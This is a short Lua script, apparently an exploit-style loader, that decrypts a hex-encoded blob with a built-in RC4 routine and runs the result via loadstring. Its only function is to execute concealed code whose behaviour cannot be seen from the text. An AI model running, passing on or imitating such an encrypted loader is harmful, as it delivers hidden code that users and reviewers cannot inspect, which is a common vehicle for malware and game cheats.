--[[ ⚓ El Capitan on top ]]
local k="aabc32cccffd0eeacbe6fd77140e7cff9be0556f48fb96f42d93bb3fa5044472"
local d="de3826a47c05f57f6b48760449cb5082f892b220fe0d0396c5cf3b4720566810662177b48ea5357000ad6463f43818e3f3bdf136b817312a6c45c25e80d3de3316adc05c0e38f81656ea7ddf9d550097052f57cb6d1dddd4182b285105e4ef2e580d8baf3c47c89520c83045710e1d1e532afc9d8687598ca2592076e29992c3acda6c010956578c060f58f0892529c3f0279c06958f8a54c024b927fa5f1d67b08550dc236d58682ecf860ea4017a98a8c533015d3783e2c3b5b2205a354f10001c31d440867e6fe75ab954d07da6a287c0bac19ac56b359fd2f10fd1346b9ccbc0444c235319117683ddbbbb5887f6bac6f4e768ae7cf3f5e154948b3d77b2eba5509097cccc2ba69023452e339f35bc9af23a4a6926021fc0a968e2aaede5d289"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
